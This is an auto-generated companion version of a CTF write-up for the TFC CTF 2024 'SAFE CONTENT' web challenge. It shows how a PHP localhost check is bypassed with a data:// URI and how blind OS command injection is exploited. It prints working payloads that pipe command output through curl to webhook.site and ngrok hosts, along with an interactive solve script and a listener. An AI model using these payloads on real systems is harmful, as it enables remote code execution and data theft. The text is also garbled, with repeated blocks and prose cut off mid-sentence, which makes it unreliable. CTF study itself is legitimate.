# SAFE CONTENT

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AFABC288F991EB76`
> Repository: siunam321/CTF-Writeups
> Original path: TFC-CTF-2024/Web/SAFE_CONTENT/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TFC-CTF-2024/Web/SAFE_CONTENT/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** TFC CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 87 solves / 100 points Author: @skyv3il Difficulty: Medium Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Solved by: @siunam 87 solves / 100 points Author: @skyv3il Difficulty: Medium Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for SAFE CONTENT and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Bypassing `localhost` Filter
- Bypassing `localhost` Filter (command 2)
- Bypassing `localhost` Filter (command 3)

## Tools

curl, python, file, wireshark, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can submit a URL and the web application responses back the URL's content to us. Let's try it! Hmm... Nothing happened. When we clicked the "Fetch Content" button, it'll send a GET request to / with parameter url. There's not much we can do in here. In this challenge, we can go to /src.php to view the source code of this challenge: Let's read the source code and see what we can find. After reviewing this web application source code, we have the following findings: 1. This

**Expected:** function isAllowedIP($url, $allowedHost) {
    $parsedUrl = parse_url($url);
    
    if (!$parsedUrl || !isset($parsedUrl['host'])) {
        return false;
    }
    
    return $parsedUrl['host'] === $allowedHost;
}
[...]
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['url'])) {
    $url = $_GET['url'];
    $allowedIP = 'localhost';
    
    if (isAllowedIP($url, $allowedIP)) {
        [...]
    }
}
...
function fetchContent($url) {
    $context = stream_context_create([
        'http' => [
            'timeout' => 5 // Timeout in seconds
        ]
    ]);

    $content = @file_get_contents($url, false, $context);
    if ($content === FALSE) {
        $error = error_get_last();
        throw new Exception("Unable to fetch content from the URL. Error: " . $error['message']);
    }
    return base64_decode($content);
}

if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['url'])) {
    [...]
    if (isAllowedIP($url, $allowedIP)) {
        $content = fetchContent($url);
        [...]
    }
}
...
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['url'])) {
    [...]
    if (isAllowedIP($url, $allowedIP)) {
        $content = fetchContent($url);
        // file upl

### exploitation: Bypassing `localhost` Filter

First off, let's figure out how to bypass the localhost filter. In the PHP world, many weird things have been implemented. For instance, PHP wrappers. Based on my experience, if there's no sanitization in PHP function file_get_contents, we could abuse PHP wrappers to achieve attacks like arbitrary file reads, RCE (Remote Code Execution). If we take a look at the PHP wrapper documentation, you'll noticed that there's a wrapper called data://, which is defined in RFC 2397. The data URI scheme is a

**Expected:** data:image/jpeg;base64,/9j/4AAQSkZJRgABAgAAZABkAAD[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:43:51(HKT)]
└> php test.php
[*] Payload: foobar
[*] URL: data:text/plain,Zm9vYmFy
[*] Parsed URL:
array(2) {
  ["scheme"]=>
  string(4) "data"
  ["path"]=>
  string(19) "text/plain,Zm9vYmFy"
}
[*] Final content: foobar
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:54:05(HKT)]
└> php test.php
[*] Payload: foobar
[*] URL: data:text@localhost/plain,Zm9vYmFy
[*] Parsed URL:
array(2) {
  ["scheme"]=>
  string(4) "data"
  ["path"]=>
  string(29) "text@localhost/plain,Zm9vYmFy"
}
[*] Final content: foobar
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:54:21(HKT)]
└> php test.php
[*] Payload: foobar
[*] URL: data://text@localhost/plain,Zm9vYmFy
[*] Parsed URL:
array(4) {
  ["scheme"]=>
  string(4) "data"
  ["host"]=>
  string(9) "localhost"
  ["user"]=>
  string(4) "text"
  ["path"]=>
  string(15) "/plain,Zm9vYmFy"
}
[*] Final content: foobar

### exploitation: Bypassing `localhost` Filter (command 2)

First off, let's figure out how to bypass the localhost filter. In the PHP world, many weird things have been implemented. For instance, PHP wrappers. Based on my experience, if there's no sanitization in PHP function file_get_contents, we could abuse PHP wrappers to achieve attacks like arbitrary file reads, RCE (Remote Code Execution). If we take a look at the PHP wrapper documentation, you'll noticed that there's a wrapper called data://, which is defined in RFC 2397. The data URI scheme is a

Documented artifact:
//:@:/

**Expected:** data:image/jpeg;base64,/9j/4AAQSkZJRgABAgAAZABkAAD[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:43:51(HKT)]
└> php test.php
[*] Payload: foobar
[*] URL: data:text/plain,Zm9vYmFy
[*] Parsed URL:
array(2) {
  ["scheme"]=>
  string(4) "data"
  ["path"]=>
  string(19) "text/plain,Zm9vYmFy"
}
[*] Final content: foobar
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:54:05(HKT)]
└> php test.php
[*] Payload: foobar
[*] URL: data:text@localhost/plain,Zm9vYmFy
[*] Parsed URL:
array(2) {
  ["scheme"]=>
  string(4) "data"
  ["path"]=>
  string(29) "text@localhost/plain,Zm9vYmFy"
}
[*] Final content: foobar
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:54:21(HKT)]
└> php test.php
[*] Payload: foobar
[*] URL: data://text@localhost/plain,Zm9vYmFy
[*] Parsed URL:
array(4) {
  ["scheme"]=>
  string(4) "data"
  ["host"]=>
  string(9) "localhost"
  ["user"]=>
  string(4) "text"
  ["path"]=>
  string(15) "/plain,Zm9vYmFy"
}
[*] Final content: foobar

### exploitation: Bypassing `localhost` Filter (command 3)

First off, let's figure out how to bypass the localhost filter. In the PHP world, many weird things have been implemented. For instance, PHP wrappers. Based on my experience, if there's no sanitization in PHP function file_get_contents, we could abuse PHP wrappers to achieve attacks like arbitrary file reads, RCE (Remote Code Execution). If we take a look at the PHP wrapper documentation, you'll noticed that there's a wrapper called data://, which is defined in RFC 2397. The data URI scheme is a

```php
$url = "data:text@localhost/plain,$base64EncodedPayload";
```

**Expected:** data:image/jpeg;base64,/9j/4AAQSkZJRgABAgAAZABkAAD[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:43:51(HKT)]
└> php test.php
[*] Payload: foobar
[*] URL: data:text/plain,Zm9vYmFy
[*] Parsed URL:
array(2) {
  ["scheme"]=>
  string(4) "data"
  ["path"]=>
  string(19) "text/plain,Zm9vYmFy"
}
[*] Final content: foobar
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:54:05(HKT)]
└> php test.php
[*] Payload: foobar
[*] URL: data:text@localhost/plain,Zm9vYmFy
[*] Parsed URL:
array(2) {
  ["scheme"]=>
  string(4) "data"
  ["path"]=>
  string(29) "text@localhost/plain,Zm9vYmFy"
}
[*] Final content: foobar
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|14:54:21(HKT)]
└> php test.php
[*] Payload: foobar
[*] URL: data://text@localhost/plain,Zm9vYmFy
[*] Parsed URL:
array(4) {
  ["scheme"]=>
  string(4) "data"
  ["host"]=>
  string(9) "localhost"
  ["user"]=>
  string(4) "text"
  ["path"]=>
  string(15) "/plain,Zm9vYmFy"
}
[*] Final content: foobar

### exploitation: Blind OS Command Injection

Now that we can bypass the localhost filter in the parsed URL, let's figure out how to exploit this blind OS command injection vulnerability! But before we test this, let's update our test script: Now, to exploit this OS command injection vulnerability, we'll need to: 1. Escape the echo command 2. Use && bitwise and operator to execute the next command 3. Comment out the rest of the intended command via # character Here's the payload: If we run the script, we shouldn't get any result: This is be

```php
| base64 > /tmp/.tfc > /dev/null 2>&1
$command = 'echo ' . $content . ' | base64 > /tmp/' . date('YmdHis') . '.tfc > /dev/null 2>&1';
echo "[*] Executed OS command: $command\n";
exec($command);
?>
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:15:31(HKT)]
└> php test.php
[*] Payload: '' && id #
[*] URL: data://text@localhost/plain,JycgJiYgaWQgIw==
[*] Parsed URL:
array(4) {
  ["scheme"]=>
  string(4) "data"
  ["host"]=>
  string(9) "localhost"
  ["user"]=>
  string(4) "text"
  ["path"]=>
  string(23) "/plain,JycgJiYgaWQgIw=="
}
[*] Final content: '' && id #
[*] Executed OS command: echo '' && id # | base64 > /tmp/20240805071534.tfc > /dev/null 2>&1
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:31:21(HKT)]
└> php test.php
[*] Payload: '' && id | base64 | curl -d @- https://webhook.site/367aade8-0921-466e-b2c7-a27889efe898 #
[*] URL: data://text@localhost/plain,JycgJiYgaWQgfCBiYXNlNjQgfCBjdXJsIC1kIEAtIGh0dHBzOi8vd2ViaG9vay5zaXRlLzM2N2FhZGU4LTA5MjEtNDY2ZS1iMmM3LWEyNzg4OWVmZTg5OCAj
[*] Parsed URL:
array(4) {
  ["scheme"]=>
  string(4) "data"
  ["host"]=>
  string(9) "localhost"
  ["user"]=>
  string(4) "text"
  ["path"]=>
  string(127) "/plain,JycgJiYgaWQgfCBiYXNlNjQgfCBjdXJsIC1kIEAtIGh0dHBzOi8vd2ViaG9vay5zaXRlLzM2N2FhZGU4LTA5MjEtNDY2ZS1iMmM3LWEyNzg4OWVmZTg5OCAj"
}
[*] Final content: '' && id | base64 | curl -d @- https://webh

### exploitation: Blind OS Command Injection (command 2)

Now that we can bypass the localhost filter in the parsed URL, let's figure out how to exploit this blind OS command injection vulnerability! But before we test this, let's update our test script: Now, to exploit this OS command injection vulnerability, we'll need to: 1. Escape the echo command 2. Use && bitwise and operator to execute the next command 3. Comment out the rest of the intended command via # character Here's the payload: If we run the script, we shouldn't get any result: This is be

```php
$payload = "'' && id #";
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:15:31(HKT)]
└> php test.php
[*] Payload: '' && id #
[*] URL: data://text@localhost/plain,JycgJiYgaWQgIw==
[*] Parsed URL:
array(4) {
  ["scheme"]=>
  string(4) "data"
  ["host"]=>
  string(9) "localhost"
  ["user"]=>
  string(4) "text"
  ["path"]=>
  string(23) "/plain,JycgJiYgaWQgIw=="
}
[*] Final content: '' && id #
[*] Executed OS command: echo '' && id # | base64 > /tmp/20240805071534.tfc > /dev/null 2>&1
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:31:21(HKT)]
└> php test.php
[*] Payload: '' && id | base64 | curl -d @- https://webhook.site/367aade8-0921-466e-b2c7-a27889efe898 #
[*] URL: data://text@localhost/plain,JycgJiYgaWQgfCBiYXNlNjQgfCBjdXJsIC1kIEAtIGh0dHBzOi8vd2ViaG9vay5zaXRlLzM2N2FhZGU4LTA5MjEtNDY2ZS1iMmM3LWEyNzg4OWVmZTg5OCAj
[*] Parsed URL:
array(4) {
  ["scheme"]=>
  string(4) "data"
  ["host"]=>
  string(9) "localhost"
  ["user"]=>
  string(4) "text"
  ["path"]=>
  string(127) "/plain,JycgJiYgaWQgfCBiYXNlNjQgfCBjdXJsIC1kIEAtIGh0dHBzOi8vd2ViaG9vay5zaXRlLzM2N2FhZGU4LTA5MjEtNDY2ZS1iMmM3LWEyNzg4OWVmZTg5OCAj"
}
[*] Final content: '' && id | base64 | curl -d @- https://webh

### exploitation: Blind OS Command Injection (command 3)

Now that we can bypass the localhost filter in the parsed URL, let's figure out how to exploit this blind OS command injection vulnerability! But before we test this, let's update our test script: Now, to exploit this OS command injection vulnerability, we'll need to: 1. Escape the echo command 2. Use && bitwise and operator to execute the next command 3. Comment out the rest of the intended command via # character Here's the payload: If we run the script, we shouldn't get any result: This is be

```php
$payload = "'' && id | base64 | curl -d @- https://webhook.site/ #";
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:15:31(HKT)]
└> php test.php
[*] Payload: '' && id #
[*] URL: data://text@localhost/plain,JycgJiYgaWQgIw==
[*] Parsed URL:
array(4) {
  ["scheme"]=>
  string(4) "data"
  ["host"]=>
  string(9) "localhost"
  ["user"]=>
  string(4) "text"
  ["path"]=>
  string(23) "/plain,JycgJiYgaWQgIw=="
}
[*] Final content: '' && id #
[*] Executed OS command: echo '' && id # | base64 > /tmp/20240805071534.tfc > /dev/null 2>&1
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:31:21(HKT)]
└> php test.php
[*] Payload: '' && id | base64 | curl -d @- https://webhook.site/367aade8-0921-466e-b2c7-a27889efe898 #
[*] URL: data://text@localhost/plain,JycgJiYgaWQgfCBiYXNlNjQgfCBjdXJsIC1kIEAtIGh0dHBzOi8vd2ViaG9vay5zaXRlLzM2N2FhZGU4LTA5MjEtNDY2ZS1iMmM3LWEyNzg4OWVmZTg5OCAj
[*] Parsed URL:
array(4) {
  ["scheme"]=>
  string(4) "data"
  ["host"]=>
  string(9) "localhost"
  ["user"]=>
  string(4) "text"
  ["path"]=>
  string(127) "/plain,JycgJiYgaWQgfCBiYXNlNjQgfCBjdXJsIC1kIEAtIGh0dHBzOi8vd2ViaG9vay5zaXRlLzM2N2FhZGU4LTA5MjEtNDY2ZS1iMmM3LWEyNzg4OWVmZTg5OCAj"
}
[*] Final content: '' && id | base64 | curl -d @- https://webh

### exploitation: Exploitation

Armed with the above information, we can write a solve script to get the flag! app.py, A Python Flask web application to catch incoming POST request: solve.py, A Python script to send our payload to the remote challenge instance: Run app.py to start our Flask web application Port forwarding our Flask web application Run the solve.py Result can be seen in our app.py log Let's get the flag! Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
from flask import Flask, request
from base64 import b64decode

app = Flask(__name__)

@app.route('/', methods=['POST'])
def index():
    formData = request.form

    result = str()
    for data in formData:
        paddedBase64EncodedResult = data + '=' * (-len(data) % 4)
        result += b64decode(paddedBase64EncodedResult).decode().strip()

    print(f'[+] We successfully received a POST body data:\n{result}')
    return ''

if __name__ == '__main__':
    app.run('0.0.0.0', port=80, debug=True)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:46(HKT)]
└> python3 app.py
 * Serving Flask app 'app'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:80
 * Running on http://{target_ip}:80
[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:26(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://2322-{REDACTED}.ngrok-free.app -> http://localhost:80
[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|16:02:34(HKT)]
└> python3 solve.py
$ id
[*] Sending payload: "" && id | base64 | curl -d @- https://2322-{REDACTED}.ngrok-free.app/ #
[*] Final URL: data://text@localhost/plain,IiI[...]
$
...
[+] We successfully received a POST body data:
uid=33(www-data) gid=33(www-data) groups=33(www-data)
127.0.0.1 - - [05/Aug/2024 16:02:58] "POST / HTTP/1.1" 200 -
...
[+] We successfully received a POST body data:
total 80K
drwxr-xr-x   1 root root 4.0K Aug  5 05:44 .
drwxr-xr-x   1 root root 4.0K Aug  5 05:44 ..
drwxr-xr-x   1 root root 4.0K Nov 1

### exploitation: Exploitation (command 2)

Armed with the above information, we can write a solve script to get the flag! app.py, A Python Flask web application to catch incoming POST request: solve.py, A Python script to send our payload to the remote challenge instance: Run app.py to start our Flask web application Port forwarding our Flask web application Run the solve.py Result can be seen in our app.py log Let's get the flag! Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
from base64 import b64encode

def solve(attackerUrl, challengeBaseUrl, command):
    payload = f'"" && {command} | base64 | curl -d @- {attackerUrl} #'
    base64EncodedPayload = b64encode(payload.encode()).decode()
    url = f'data://text@localhost/plain,{base64EncodedPayload}'
    print(f'[*] Sending payload: {payload}')
    print(f'[*] Final URL: {url}')

    requests.get(f'{challengeBaseUrl}/', params={ 'url': url })

if __name__ == '__main__':
    attackerUrl = 'https://2322-{REDACTED}.ngrok-free.app/'
    challengeBaseUrl = 'http://challs.tfcctf.com:31936'

    try:
        while True:
            command = input('$ ')
            solve(attackerUrl, challengeBaseUrl, command)
    except KeyboardInterrupt:
        print('\n[*] Bye!')
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:46(HKT)]
└> python3 app.py
 * Serving Flask app 'app'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:80
 * Running on http://{target_ip}:80
[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:26(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://2322-{REDACTED}.ngrok-free.app -> http://localhost:80
[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|16:02:34(HKT)]
└> python3 solve.py
$ id
[*] Sending payload: "" && id | base64 | curl -d @- https://2322-{REDACTED}.ngrok-free.app/ #
[*] Final URL: data://text@localhost/plain,IiI[...]
$
...
[+] We successfully received a POST body data:
uid=33(www-data) gid=33(www-data) groups=33(www-data)
127.0.0.1 - - [05/Aug/2024 16:02:58] "POST / HTTP/1.1" 200 -
...
[+] We successfully received a POST body data:
total 80K
drwxr-xr-x   1 root root 4.0K Aug  5 05:44 .
drwxr-xr-x   1 root root 4.0K Aug  5 05:44 ..
drwxr-xr-x   1 root root 4.0K Nov 1

### exploitation: Exploitation (command 3)

Armed with the above information, we can write a solve script to get the flag! app.py, A Python Flask web application to catch incoming POST request: solve.py, A Python script to send our payload to the remote challenge instance: Run app.py to start our Flask web application Port forwarding our Flask web application Run the solve.py Result can be seen in our app.py log Let's get the flag! Flag: <REDACTED_FLAG>

```bash
ls -lah /
[*] Sending payload: "" && ls -lah / | base64 | curl -d @- https://2322-{REDACTED}.ngrok-free.app/ #
[*] Final URL: data://text@localhost/plain,IiI[...]
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:46(HKT)]
└> python3 app.py
 * Serving Flask app 'app'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:80
 * Running on http://{target_ip}:80
[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|15:56:26(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://2322-{REDACTED}.ngrok-free.app -> http://localhost:80
[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SAFE_CONTENT)-[2024.08.05|16:02:34(HKT)]
└> python3 solve.py
$ id
[*] Sending payload: "" && id | base64 | curl -d @- https://2322-{REDACTED}.ngrok-free.app/ #
[*] Final URL: data://text@localhost/plain,IiI[...]
$
...
[+] We successfully received a POST body data:
uid=33(www-data) gid=33(www-data) groups=33(www-data)
127.0.0.1 - - [05/Aug/2024 16:02:58] "POST / HTTP/1.1" 200 -
...
[+] We successfully received a POST body data:
total 80K
drwxr-xr-x   1 root root 4.0K Aug  5 05:44 .
drwxr-xr-x   1 root root 4.0K Aug  5 05:44 ..
drwxr-xr-x   1 root root 4.0K Nov 1

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TFC-CTF-2024/Web/SAFE_CONTENT/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TFC-CTF-2024/Web/SAFE_CONTENT/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
